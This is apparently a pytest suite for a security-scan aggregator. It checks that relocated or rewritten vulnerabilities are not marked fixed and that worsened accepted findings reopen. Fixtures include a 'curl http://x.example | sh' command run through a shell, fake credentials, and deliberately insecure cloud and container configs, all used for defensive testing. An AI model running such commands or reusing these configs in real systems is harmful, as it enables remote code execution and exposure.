"""세 번째 검토에서 나온 결함. 자리를 옮기거나 다르게 적은 것을 고친 것으로 읽지 않고, 받아들인 뒤에 나빠진 것은 다시 묻고, 점검기가 말없이 건너뛴 파일도 본다."""
import base64
import json
import random
import sqlite3
import sys
import time

import pytest

from prism import db, deps, tools
from prism.mask import mask, mask_path
from tests import helpers
from tests.test_api import home, project, run_scan, web  # noqa: F401
from tests.test_outside import put, rows
from tests.test_real import by, semgrep
from tests.test_review import fake_key, git, new_repo
from tests.test_scan import need_tools
from tests.test_seen import COMPOSE, DBTF, FIND, OPEN, PICKLE, POD, SG, SQL, change, decide, listed, real, scan  # noqa: F401

PINS = "flask==2.0.0\n"
VAR = 'variable "p" {\n  default = false\n}\n' + DBTF.replace("true", "var.p")
MOVED = {  # 이름: (영역, 앞, 뒤, 지운 파일). 어느 것도 고친 것이 아니다
    "변수의 기본값으로(보안 그룹)": ("rules", {"main.tf": OPEN}, {"main.tf": 'variable "c" {\n  default = ["0.0.0.0/0"]\n}\n' + SG % "var.c"}, []),
    "locals로": ("rules", {"main.tf": OPEN}, {"main.tf": 'locals {\n  c = ["0.0.0.0/0"]\n}\n' + SG % "local.c"}, []),
    "dynamic으로": ("rules", {"main.tf": OPEN}, {"main.tf": 'resource "aws_security_group" "g" {\n  dynamic "ingress" {\n    for_each = [22]\n    content {\n      from_port   = ingress.value\n      to_port     = ingress.value\n      protocol    = "tcp"\n      cidr_blocks = ["0.0.0.0/0"]\n    }\n  }\n}\n'}, []),
    ".tf.json으로": ("rules", {"main.tf": OPEN}, {"main.tf": "locals { a = 1 }\n", "sg.tf.json": json.dumps({"resource": {"aws_security_group": {"g": {"ingress": [{"from_port": 22, "to_port": 22, "protocol": "tcp", "cidr_blocks": ["0.0.0.0/0"]}]}}}})}, []),
    "다른 폴더의 tfvars로": ("config", {"main.tf": DBTF}, {"main.tf": VAR, "envs/prod/terraform.tfvars": "p = true\n"}, []),
    "한 줄로 적은 tfvars.json으로": ("config", {"main.tf": DBTF}, {"main.tf": VAR, "config/prod.tfvars.json": '{"p": true}'}, []),
    "Terragrunt의 inputs로": ("config", {"db/main.tf": DBTF}, {"db/main.tf": VAR, "live/prod/terragrunt.hcl": "inputs = {\n  p = true\n}\n"}, []),
    "YAML에서 읽는 값으로": ("config", {"main.tf": DBTF}, {"main.tf": DBTF.replace("true", 'yamldecode(file("c.yaml")).p'), "c.yaml": "p: true\n"}, []),
    "모듈 안으로": ("config", {"main.tf": DBTF}, {"main.tf": 'module "db" {\n  source = "./m"\n}\n', "m/main.tf": DBTF.replace('"d"', '"this"')}, []),
    "메서드를 다른 파일의 함수로": ("code", {"a.py": "class A:\n    def f(self, t):\n        self.db.execute(\"SELECT * FROM %s\" % t)\n"}, {"a.py": "x = 1\n", "b.py": "def g(db, t):\n    db.execute(\"SELECT * FROM %s\" % t)\n"}, []),
    "Pod를 다른 파일의 Deployment로": ("config", {"pod.yaml": POD.format("a")}, {"web.yaml": "apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: web\nspec:\n  template:\n    spec:\n      containers:\n      - name: web\n        image: x:1\n        securityContext:\n          privileged: true\n"}, ["pod.yaml"]),
    ".env의 다른 이름으로": ("rules", {"compose.yml": COMPOSE}, {"compose.yml": COMPOSE.replace("root1234", "${ROOT_PW}"), ".env": "ROOT_PW=root1234\n"}, []),
    **{f"Dockerfile에서 {x}": ("deps", {"requirements.txt": PINS}, {"Dockerfile": f"FROM python:3.12\nRUN {x}\n"}, ["requirements.txt"]) for x in (
        '["pip", "install", "flask==2.0.0"]', "pip --no-cache-dir install flask==2.0.0", "uv add flask==2.0.0", "uv pip install --system flask==2.0.0", "pipx install flask==2.0.0", "poetry add flask==2.0.0")},
}


@need_tools
@pytest.mark.parametrize("name", MOVED)
def test_writing_it_another_way_is_not_fixing_it(tmp_path, name):
    area, before, after, gone = MOVED[name]
    one, _, got = change(tmp_path, before, after, gone)
    was = {f["key"] for f in by(one, area) if f["rule"] in ("sg-admin-open-to-world", "AWS-0180", "B608", "KSV-0017", "compose-default-password") or area == "deps"}
    left = {x["finding"]["rule"]: (x["change"], x.get("why")) for x in got if x["key"] in was}
    assert left and {c for c, _ in left.values()} == {"incomparable"}, left


@need_tools
@pytest.mark.parametrize("rule,before,after,gone", [
    ("AWS-0180", {"db.tf": DBTF}, {"db.tf": DBTF.replace("true", "false"), "s3.tf": 'variable "e" {}\nresource "aws_s3_bucket" "b" {\n  bucket = var.e\n}\n'}, []),  # 상관없는 자원의 변수
    ("AWS-0180", {"db/main.tf": DBTF}, {"db/main.tf": DBTF.replace("true", "false"), "web/main.tf": 'variable "p" {}\nresource "aws_db_instance" "x" {\n  publicly_accessible = var.p\n}\n'}, []),  # 상관없는 폴더
    ("B301", {"a.py": PICKLE}, {"a.py": "import json\njson.loads(x)\n", "notes/x.ipynb": '{"cells": []}'}, []),
    ("compose-db-port-published", {"compose.yml": COMPOSE}, {"compose.yml": COMPOSE.replace('"3306:3306"', '"127.0.0.1:3306:3306"') + "  app:\n    image: a\n    ports: [\"${P}:80\"]\n    env_file: .env\n"}, []),
    ("compose-default-password", {"compose.yml": COMPOSE}, {"compose.yml": COMPOSE.replace("MYSQL_ROOT_PASSWORD: root1234", "MYSQL_ROOT_PASSWORD_FILE: /run/secrets/db_root_password")}, []),  # Docker가 권하는 방법
    ("sg-admin-open-to-world", {"main.tf": OPEN}, {"main.tf": SG % '["10.0.0.0/8"]'}, []),
    ("B301", {"a.py": PICKLE, "b.txt": "x"}, {}, ["a.py"])])
def test_a_real_fix_next_to_other_changes_is_confirmed(tmp_path, rule, before, after, gone):
    _, _, got = change(tmp_path, before, after, gone)
    assert {(x["change"], x.get("why")) for x in got if x["finding"]["rule"] == rule} == {("verified", None)}


def states(web, P, rule):  # noqa: F811
    return sorted((x["file"], x["status"]) for x in web("GET", f"{P}/findings?size=200")["rows"] if x["rule"] == rule)


@need_tools
def test_moved_stays_moved_at_the_third_scan(web, real, monkeypatch, tmp_path):  # noqa: F811
    """옮겨진 자리는 다음 점검부터 '전에도 있던 것'이다. 그때 앞의 것을 고친 것으로 바꾸면 안 된다."""
    P, (one, two, _) = project(web), change(tmp_path, {"a.py": PICKLE, "x.txt": "1"}, {"b.py": PICKLE}, ["a.py"])
    for r in (one, two, two):
        run_scan(web, P, monkeypatch, r)
    assert states(web, P, "B301") == [("a.py", "incomparable"), ("b.py", "open")]


@need_tools
def test_an_aside_that_went_away_is_neither_open_nor_fixed(web, real, monkeypatch, tmp_path):  # noqa: F811
    P, (one, two, got) = project(web), change(tmp_path, {"tests/test_a.py": "def test_a():\n    assert 1\n", "a.py": "x = 1\n"}, {"tests/test_a.py": "def test_a():\n    pass\n"})
    assert {x["change"] for x in got if x["finding"]["rule"] == "B101"} == {"incomparable"}
    run_scan(web, P, monkeypatch, one)
    assert states(web, P, "B101") == [("tests/test_a.py", "aside")]
    other = {**two, "input": {**two["input"], "source": {**two["input"]["source"], "root": "b" * 40}}}  # 다른 저장소의 점검
    run_scan(web, P, monkeypatch, other)
    assert states(web, P, "B101") == [("tests/test_a.py", "aside")]
    run_scan(web, P, monkeypatch, two)
    row = next(x for x in web("GET", f"{P}/findings?size=200")["rows"] if x["rule"] == "B101")
    assert row["status"] == "verified" and "고친 것으로 세지 않음" in row["status_reason"]
    assert next(a for a in web("GET", f"{P}/trust")["areas"] if a["key"] == "code")["state"] == "ready"


PORT = lambda p: OPEN.replace("22", str(p))  # noqa: E731
CAPS = "services:\n  vpn:\n    image: a\n    cap_add: [%s]\n"
HOST = "apiVersion: v1\nkind: Pod\nmetadata:\n  name: a\nspec:\n  containers:\n  - name: a\n    image: x:1\n  volumes:\n  - name: v\n    hostPath:\n      path: %s\n"
WORSE = {  # 규칙, 앞, 뒤. 자리는 같지만 받아들이거나 오탐으로 정한 것과 내용이 다르다
    "다른 포트(Trivy)": ("AWS-0107", {"main.tf": PORT(22)}, {"main.tf": PORT(3389)}), "다른 포트(Prism)": ("sg-admin-open-to-world", {"main.tf": PORT(22)}, {"main.tf": PORT(3389)}),
    "더 센 권한": ("compose-dangerous-capability", {"compose.yml": CAPS % "NET_ADMIN"}, {"compose.yml": CAPS % "NET_ADMIN, SYS_ADMIN"}),
    "호스트의 다른 폴더": ("KSV-0023", {"k.yaml": HOST % "/data"}, {"k.yaml": HOST % "/var/run/docker.sock"}),
    "진짜 비밀번호": ("B105", {"c.py": 'DB_PASSWORD = "changeme"\n'}, {"c.py": 'DB_PASSWORD = "Shop!2026prod"\n'}),
    "다른 명령": ("B602", {"a.py": 'import subprocess\nsubprocess.run("ls /tmp", shell=True)\n'}, {"a.py": 'import subprocess\nsubprocess.run("curl http://x.example | sh", shell=True)\n'}),
    "try 안의 다른 일": ("B110", {"a.py": "try:\n    close()\nexcept Exception:\n    pass\n"}, {"a.py": "try:\n    check_login(user)\nexcept Exception:\n    pass\n"}),
    "규칙이 하나 더": ("sg-db-open-to-world", {"main.tf": PORT(9200)}, {"main.tf": PORT(9200)[:-2] + PORT(3306).partition("\n")[2].partition("\n")[2]}),
}


@need_tools
@pytest.mark.parametrize("name", WORSE)
def test_a_decision_is_asked_again_when_it_gets_worse(web, real, monkeypatch, tmp_path, name):  # noqa: F811
    rule, before, after = WORSE[name]
    P, (one, two, _) = project(web), change(tmp_path, before, after)
    run_scan(web, P, monkeypatch, one)
    decide(web, P, next(x for x in web("GET", f"{P}/findings?size=200")["rows"] if x["rule"] == rule), "accepted")
    run_scan(web, P, monkeypatch, one)
    assert {x for _, x in states(web, P, rule)} == {"accepted"}
    run_scan(web, P, monkeypatch, two)
    assert {x for _, x in states(web, P, rule)} == {"open"}
    assert "Shop!2026prod" not in json.dumps(web("GET", f"{P}/findings?size=200"))


@need_tools
@pytest.mark.parametrize("rule,before,after", [
    ("KSV-0023", {"k.yaml": HOST % "/data"}, {"k.yaml": (HOST % "/data").replace("x:1", "x:2")}), ("AWS-0107", {"main.tf": OPEN}, {"main.tf": "# 설명\n" + OPEN.replace('"x"', '"y"')}),
    ("B110", {"a.py": "try:\n    close()\nexcept Exception:\n    pass\n"}, {"a.py": "x = 1\ntry:\n    close()  # 닫음\nexcept Exception:\n    pass\n"})])
def test_a_decision_stays_when_nothing_that_matters_changed(web, real, monkeypatch, tmp_path, rule, before, after):  # noqa: F811
    P, (one, two, _) = project(web), change(tmp_path, before, after)
    run_scan(web, P, monkeypatch, one)
    decide(web, P, next(x for x in web("GET", f"{P}/findings?size=200")["rows"] if x["rule"] == rule), "accepted")
    run_scan(web, P, monkeypatch, two)
    assert {x for _, x in states(web, P, rule)} == {"accepted"}


@need_tools
def test_twins_are_numbered_by_where_they_are(tmp_path):
    """Trivy는 같은 규칙의 결과를 돌릴 때마다 다른 순서로 적는다."""
    repo = new_repo(tmp_path / "r", {"k.yaml": "---\n".join(POD.format("a").replace("name: a", f"name: a\n  namespace: n{n}", 1) for n in range(4))})
    got = [{f["key"]: f["line"] for f in by(scan(repo), "config")} for _ in range(4)]
    assert got[0] == got[1] == got[2] == got[3] and len({n for k, n in got[0].items() if "KSV-0017" in k}) == 4


def test_old_names_are_carried_only_when_the_code_is_the_same(web, real, monkeypatch, tmp_path):  # noqa: F811
    """0.4.0의 이름은 줄 번호다. 앞 함수를 지우고 뒤에 하나를 더하면 다른 함수가 같은 줄, 같은 수로 온다."""
    P, (one, two, _) = project(web), change(tmp_path, {"app.py": SQL + FIND}, {"app.py": FIND + "\n" + SQL.replace("report", "other")})
    for n, f in enumerate(by(one, "code"), 1):
        f["key"] = f"bandit|{f['rule']}|{f['file']}|{n}"
        [f.pop(k) for k in ("at", "twins", "detail")]
    run_scan(web, P, monkeypatch, one)
    decide(web, P, listed(web, P, "B608")[2])
    run_scan(web, P, monkeypatch, two)
    assert {x for _, x in states(web, P, "B608")} == {"open"}


# ---------------- 비밀값
SKIPPED = ["conf.zip.py", "a.tar.d/x.py", "notes.xz", "x.7z.txt", "deploy.gz.env"]
FIRST = {"pdf": "%PDF-1.4\n", "ps": "%!\n", "mz": "MZ = 1\n", "rtf": "{\\rtf1\n", "sqlite": "SQLite is good\n"}


@need_tools
def test_files_that_the_scanner_skips_are_read(tmp_path):
    """Gitleaks는 이름에 .zip 등이 들었거나, 첫 글자가 문서나 실행 파일 같거나, UTF-16으로 적은 글 파일을 아무 말 없이 건너뛴다."""
    line = lambda: f'aws_key = "{fake_key()}"\n'  # noqa: E731
    files = {n: line().encode() for n in SKIPPED} | {f"first/{n}.py": (x + line()).encode() for n, x in FIRST.items()} | {"w/utf16.ps1": ("$a = 1\n" + line()).encode("utf-16"), "w/be.txt": b"\xfe\xff" + line().encode("utf-16-be"), "plain.py": line().encode()}
    repo = new_repo(tmp_path / "r", {"README.md": "x"})
    for n, x in files.items():
        (repo / n).parent.mkdir(parents=True, exist_ok=True)
        (repo / n).write_bytes(x)
    r = scan(repo)
    assert {f["file"] for f in by(r, "uncommitted")} == set(files) and r["areas"]["uncommitted"]["status"] == "ok"
    git(repo, "add", "-A")
    git(repo, "commit", "-qm", "c")
    r = scan(repo)
    for area in ("source", "history"):
        assert {f["file"] for f in by(r, area)} == set(files) and r["areas"][area]["status"] == "ok", area
    assert {f["line"] for f in by(r, "source") if f["file"] == "w/utf16.ps1"} == {2}


@need_tools
def test_a_link_that_became_a_file_is_read(tmp_path):
    repo = new_repo(tmp_path / "r", {"README.md": "x"})
    (repo / "conf").symlink_to("README.md")
    git(repo, "add", "-A")
    git(repo, "commit", "-qm", "link")
    (repo / "conf").unlink()
    (repo / "conf").write_text(f'aws_key = "{fake_key()}"\n')
    git(repo, "add", "-A")
    git(repo, "commit", "-qm", "file")
    assert {f["file"] for f in by(scan(repo), "history")} == {"conf"}


def sub(tmp_path, name):
    (tmp_path / name).mkdir()
    return tmp_path / name


@need_tools
def test_a_value_that_is_still_there_is_not_gone(tmp_path):
    word = helpers.word()
    one, two, got = change(tmp_path, {"conf.py": f'db_password = "{word}"\n'}, {"conf.py": f'connect("db", "{word}")\n'})
    assert by(one, "source") and by(two, "source") and two["secrets"]["source"] == two["secrets"]["history"]  # 규칙에는 걸리지 않지만 값은 그대로다
    assert {x["change"] for x in got if x["finding"]["area"] == "source"} == {"remains"}
    assert word not in json.dumps(two)
    three = change(sub(tmp_path, "b"), {"conf.py": f'db_password = "{word}"\n'}, {"settings.py": f'db_password = "{word}"\n'}, ["conf.py"])[2]
    assert {x["change"] for x in three if x["finding"]["file"] == "conf.py" and x["finding"]["area"] == "source"} == {"incomparable"}
    four = change(sub(tmp_path, "c"), {"conf.py": f'db_password = "{word}"\n'}, {"conf.py": "import os\ndb_password = os.environ['DB']\n"})
    assert not by(four[1], "source") and {x["change"] for x in four[2] if x["finding"]["area"] == "source"} == {"verified"}


@need_tools
def test_two_certificates_are_two_findings(web, real, monkeypatch, tmp_path):  # noqa: F811
    P, repo, done = project(web), new_repo(tmp_path / "r", {"README.md": "x"}), []
    for n, name in enumerate(("tests/a.p12", "prod.p12")):
        (repo / name).parent.mkdir(exist_ok=True)
        (repo / name).write_bytes(b"\x30\x82" + bytes([n] * 50))
        git(repo, "add", "-A")
        git(repo, "commit", "-qm", name)
        done.append(scan(repo))
    assert len(done[1]["secrets"]["source"]) == len(done[1]["secrets"]["history"]) == 2
    run_scan(web, P, monkeypatch, done[0])
    decide(web, P, next(x for x in web("GET", f"{P}/findings?size=200")["rows"] if x["rule"] == "pkcs12-file" and x["area"] == "source"))
    run_scan(web, P, monkeypatch, done[1])
    assert dict(states(web, P, "pkcs12-file"))["prod.p12"] == "open"


@need_tools
def test_go_checksums_are_shown_as_checksums_only_in_a_real_list(tmp_path):
    rnd = random.Random(3)
    sums = "".join(f"example.com/api/token{n} v1.{n}.0 h1:{base64.b64encode(rnd.randbytes(32)).decode()}\nexample.com/api/token{n} v1.{n}.0/go.mod h1:{base64.b64encode(rnd.randbytes(32)).decode()}\n" for n in range(60))
    r = scan(new_repo(tmp_path / "a", {"go.sum": sums, "x/go.sum": sums + f'aws_key = "{fake_key()}"\n'}))
    got = {name: {bool(f.get("aside")) for f in by(r, "source") if f["file"] == name} for name in ("go.sum", "x/go.sum")}
    assert got["go.sum"] <= {True} and got["x/go.sum"] == {False}  # 한 줄이라도 다른 것이 있으면 목록으로 믿지 않는다


@need_tools
def test_a_removed_file_that_was_never_committed_is_closed(web, real, monkeypatch, tmp_path):  # noqa: F811
    P, repo = project(web), new_repo(tmp_path / "r", {"README.md": "x"})
    (repo / ".env").write_text(f'aws_key = "{fake_key()}"\n')
    one = scan(repo)
    (repo / ".env").unlink()
    r = scan(repo)
    assert r["areas"]["uncommitted"]["status"] == "not_applicable"
    run_scan(web, P, monkeypatch, one)
    assert states(web, P, "aws-access-token") == [(".env", "open")]
    run_scan(web, P, monkeypatch, r)
    assert states(web, P, "aws-access-token") == [(".env", "verified")]


# ---------------- 다른 도구의 결과: '없어짐'은 같은 폴더에서 돌린 결과끼리만 말한다
def based(doc, uri):
    doc["runs"][0]["originalUriBaseIds"] = {"%SRCROOT%": {"uri": uri}}
    return doc


@pytest.mark.parametrize("full", [True, False])
def test_two_services_with_their_own_folder_do_not_close_each_other(web, full):  # noqa: F811
    P, A, B = project(web), "/home/kim/shop/svc-a/", "/home/kim/shop/svc-b/"
    one = lambda base, *f: based(semgrep(*f, head=base if full else ""), "file://" + base)  # noqa: E731
    put(web, P, one(A, (0, "src/app.js", 3, False), (1, "src/db.js", 9, False)))
    for line in (5, 6):  # 두 번째부터 앞의 svc-b와 맞는다고 svc-a까지 없어진 것이 되면 안 된다
        put(web, P, one(B, (2, "src/x.js", line, False)))
        assert {x["file"]: x["state"] for x in rows(web, P)} == {"src/app.js": "unknown", "src/db.js": "unknown", "src/x.js": "new" if line == 5 else "remains"}
    put(web, P, one(A, (0, "src/app.js", 3, False)))  # svc-a를 다시 돌리면 그때 없어진 것을 안다
    assert {x["file"]: x["state"] for x in rows(web, P)} == {"src/app.js": "remains", "src/db.js": "gone", "src/x.js": "unknown"}


def test_an_empty_result_closes_only_when_the_place_is_known(web):  # noqa: F811
    P = project(web)
    put(web, P, semgrep((0, "src/a.js", 3, False)))
    put(web, P, semgrep())
    assert [x["state"] for x in rows(web, P)] == ["gone"]
    Q = project(web, name="two")
    put(web, Q, based(semgrep((0, "src/a.js", 3, False)), "file:///a/x/"))
    put(web, Q, based(semgrep((1, "src/b.js", 3, False)), "file:///a/y/"))
    put(web, Q, semgrep())
    assert {x["state"] for x in rows(web, Q)} == {"unknown"}


# ---------------- 큰 자료와 이상한 자료
@need_tools
def test_the_home_folder_and_passwords_do_not_come_in_with_lock_files(tmp_path):
    r = scan(new_repo(tmp_path / "r", {"requirements.txt": "flask==2.0.0\n-r /home/gildong/req/base.txt\n", "Dockerfile": "FROM alpine:3\nRUN pip install --some-token hunter2abc flask\n",
                                       "package-lock.json": json.dumps({"name": "a", "version": "1", "lockfileVersion": 1, "dependencies": {"x": {"version": "git+https://bot:summer2025@git.example/x.git#1"}}}), "package.json": '{"dependencies": {"x": "*"}}'}))
    assert not [w for w in ("gildong", "hunter2abc", "summer2025") if w in json.dumps(r)]
    assert {"requirements.txt", "Dockerfile"} <= {g["file"] for g in r["areas"]["deps"]["gaps"]}


@pytest.mark.parametrize("text,names", [
    ('RUN ["pip", "install", "a==1", "-r", "x.txt"]', ["a"]), ("RUN pip --proxy http://p install a", ["a"]), ("RUN yarn install --frozen-lockfile && pnpm install && poetry install --only main && npm ci", []),
    ("RUN python -m pip install -U pip a", ["a"]), ("RUN pnpm --filter web add a@1 && npm i -g b", ["a", "b"]), ('RUN ["pip", "install"', []), ("RUN pip install --token secretword a", ["읽을 수 없는 줄", "a"])])
def test_packages_written_in_a_dockerfile(text, names):
    assert deps.installs("FROM x\n" + text + "\n") == names


def test_a_scanner_that_eats_the_memory_is_stopped(monkeypatch):
    monkeypatch.setattr(tools, "MEMORY", 200 << 20)
    t = time.monotonic()
    r = tools.run([sys.executable, "-c", "import time\nx = [bytearray(b'1' * (10 << 20)) for _ in range(60)]\ntime.sleep(60)"], timeout=60)
    assert r.status != "ok" and "메모리" in r.note and time.monotonic() - t < 30


def test_many_moved_results_do_not_hold_the_lock(web):  # noqa: F811
    P = project(web)

    def doc(n):
        out = semgrep(*[(i % 3, f"src/d{i % 9}/f.js", n + i, False) for i in range(3000)])
        for i, r in enumerate(out["runs"][0]["results"]):
            r["message"]["text"] = f"password: Hunter{i}abc in handler {i}"
        return out
    put(web, P, doc(1))
    t = time.monotonic()
    put(web, P, doc(2))
    assert time.monotonic() - t < 6  # 앞 결과의 수와 곱해 견주던 때에는 16초쯤 걸렸다


@pytest.mark.parametrize("text,kept", [("db_pass='abcd1234'", False), ("the test_pass: 12 of 14", True), ("curl -u bob:pw1234 x", False), ("curl -u http://localhost:80 x", True), ("ls -u www-data:www-data", True)])
def test_passwords_are_masked_and_plain_words_are_not(text, kept):
    assert (mask(text) == text) == kept


def test_folders_named_users_inside_the_repository_stay():
    assert mask_path("app/users/views.py") == "app/users/views.py" and mask_path("./users/views.py") == "./users/views.py"
    assert "server" not in mask_path("//server/share/kim/a.py") and "kim" not in mask_path("/home/kim/a.py")


def test_the_upgrade_can_be_run_again(home):  # noqa: F811
    """올리는 도중에 꺼졌으면 칸은 이미 더해져 있고 번호는 옛것이다."""
    db.reset()
    db.migrate()
    c = sqlite3.connect(home / "prism.db")
    c.execute("UPDATE alembic_version SET version_num = '0004'")
    c.commit(), c.close()
    db.reset()
    db.migrate()
    c = sqlite3.connect(home / "prism.db")
    assert c.execute("SELECT version_num FROM alembic_version").fetchone() == ("0005",) and "home" in [x[1] for x in c.execute("PRAGMA table_info(ext_runs)")]
